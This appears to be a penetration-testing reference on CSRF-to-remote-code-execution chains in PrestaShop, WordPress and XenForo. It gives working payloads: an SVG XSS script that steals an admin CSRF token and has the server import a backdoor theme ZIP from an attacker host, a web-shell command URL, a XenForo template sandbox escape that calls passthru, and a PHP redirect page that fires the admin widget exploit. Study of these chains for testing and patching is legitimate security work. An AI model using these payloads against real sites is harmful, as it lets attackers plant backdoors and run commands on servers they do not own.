# CSRF to RCE: Application-Level Chain Patterns

---

## Pattern 1: CSRF File Upload → SVG XSS → Token Extraction → Theme ZIP Deploy → RCE (PrestaShop)

**Vulnerability class:** CSRF on upload (no token) → stored SVG XSS → CSRF token theft → ZIP extraction RCE

### Chain

1. CSRF on file manager upload (no token) → malicious SVG uploaded to CDN path
2. SVG XSS triggers when admin loads image → JS runs in admin's browser
3. SVG payload fetches theme import page, extracts CSRF token from HTML
4. POST malicious ZIP (`backdoor.php`) to theme import endpoint using extracted token
5. PrestaShop extracts ZIP without sanitizing PHP files → shell in theme directory

### Step 1: CSRF Upload

```html
<script>
  var xhr = new XMLHttpRequest();
  xhr.open("POST", "http://target/admin501to49xz/filemanager/upload.php", true);
  xhr.withCredentials = true;
  // multipart/form-data body with evil.svg
  xhr.send(formData);
</script>
```

SVG lands at: `http://target/img/cms/evil.svg`

### Step 2: SVG XSS Payload

```xml
<svg xmlns="http://www.w3.org/2000/svg">
<script>
  $.get(admin_url + '/improve/design/themes/import', function(html) {
    var token = html.match(/_token(.{44})/)[0].split('=')[1];
    var fd = new FormData();
    fd.append('import_theme[import_from_web]', 'http://evil.server/backdoor-theme.zip');
    fd.append('import_theme[_token]', token);
    $.ajax({ url: admin_url + '/improve/design/themes/import', data: fd, method: 'POST' });
  });
</script>
</svg>
```

### Step 3: Shell Access

```
http://target/themes/{theme-name}/backdoor.php?cmd=id
```

### Single-click flow

1. Admin visits attacker link → SVG uploads to CDN
2. Page loads SVG in iframe → XSS → theme ZIP imported
3. Shell at predictable path — no further interaction

### Testing notes

- Check ALL upload endpoints for missing CSRF tokens — admin file managers often overlooked
- SVG = executable JS, commonly missed as dangerous upload type
- Theme/plugin ZIP imports in CMS platforms often extract without sanitizing PHP
- CSRF tokens on one endpoint don't protect others — check each action individually

---

## Pattern 2: CSRF on Comment Submission → Logic Flaw Chain → RCE (WordPress CVE-2019-9787)

**Vulnerability class:** CSRF + logic flaw + sanitization error → unauthenticated RCE

**Affected:** WordPress < 5.1.1

### Chain

1. **CSRF**: no valid token required for exploit path through comment submission
2. **Logic flaws**: multiple validation bypasses in comment submission/parsing
3. **Sanitization errors**: insufficient escaping in comment rendering
4. **Combined**: CSRF payload injects and executes code server-side

**Conditions:** WordPress < 5.1.1, comments enabled (default), admin visits attacker's page while authenticated.

**Fixed:** WordPress 5.1.1

### Testing notes (CMS CSRF)

1. Test whether comment/post/form endpoints require valid CSRF tokens
2. Look for CSRF + injection + privilege escalation chains
3. Consider whether lower-privilege actions chain to higher-privilege outcomes
4. Test all authenticated endpoints including plugin/theme functionality
5. Default-enabled features (comments, pingbacks) = high-value — max coverage

---

## Pattern 3: Stored CSRF via BB Code `[img]` → GET Admin Endpoint → Template Sandbox Escape → PHP Callback RCE (XenForo CVE-2024-38457/38458)

**Vulnerability class:** Stored CSRF via BB Code → GET admin action (no CSRF check) → template sandbox escape → arbitrary PHP callback

**Affected:** XenForo ≤ 2.2.14

### Chain

1. BB Code `[img]` creates stored GET request to attacker URL
2. Attacker server responds 302 to admin widget save endpoint
3. Widget save accepts GET without anti-CSRF validation
4. Widget template contains sandbox escape calling `array_filter` with attacker callback
5. Widget renders on every forum page → OS command executes

### Vulnerability 1: Template Sandbox Escape (CVE-2024-38458)

```
{{ $xf.app.em.getRepository('XF\Util\Arr').filterRecursive(['id'],'passthru') }}
```

Executes `passthru('id')` → OS `id` command.

### Vulnerability 2: CSRF via GET Widget Save (CVE-2024-38457)

XenForo only performs CSRF checks on POST — widget save works via GET with no token:

```
/admin.php?widgets/save&definition_id=html&widget_key=RCE&positions[pub_sidebar_top]=1&display_condition=true&options[template]={{$xf.app.em.getRepository('XF\Util\Arr').filterRecursive(['id'],'passthru')}}
```

### BB Code Delivery

```bbcode
[img]http://attacker.website/exploit.php[/img]
```

```php
<?php
$url = "http://target.website/xenforo/";
header("Location: {$url}admin.php?widgets/save&definition_id=html&widget_key=RCE&positions[pub_sidebar_top]=1&display_condition=true&options[template]={{\$xf.app.em.getRepository('XF\\Util\\Arr').filterRecursive(['id'],'passthru')}}");
?>
```

### Full chain

1. Attacker post/PM with `[img]` BB Code
2. Admin views → browser loads `<img>` → GET fires to attacker server
3. 302 redirect → widget save with RCE template (no CSRF protection)
4. Widget persists → every forum page load executes OS command

**Key properties:**
- Stored: admin only needs to view thread/PM
- Persistent: widget survives until removed; every page re-executes
- Zero-click for admin via PM targeting

**Fixed:** XenForo 2.2.16 Patch 2

### Testing notes (forum/template engine)

- Check admin endpoints for GET-based state changes
- Test template engines for sandbox escapes via object traversal chains
- `[img]` and media BB Code = stored CSRF vectors
- Redirect chains from attacker domains bypass URL filtering

---

## General CSRF-to-RCE Testing Methodology

| Step | What to look for |
|---|---|
| Identify CSRF surface | File upload, admin actions, widget/theme save, comment submission — missing tokens |
| Identify execution primitive | PHP upload, ZIP extract → PHP, template injection, comment injection |
| Bridge gap | SVG XSS for token theft, BB Code `[img]` for stored GET CSRF, CORS-exploitable same-site endpoints |
| Chain conditions | SameSite cookies, CORS preflight avoidance, origin bypass, missing header validation |
| Impact escalation | Single-click (link), zero-click (stored img tag), persistent (widget/plugin) |
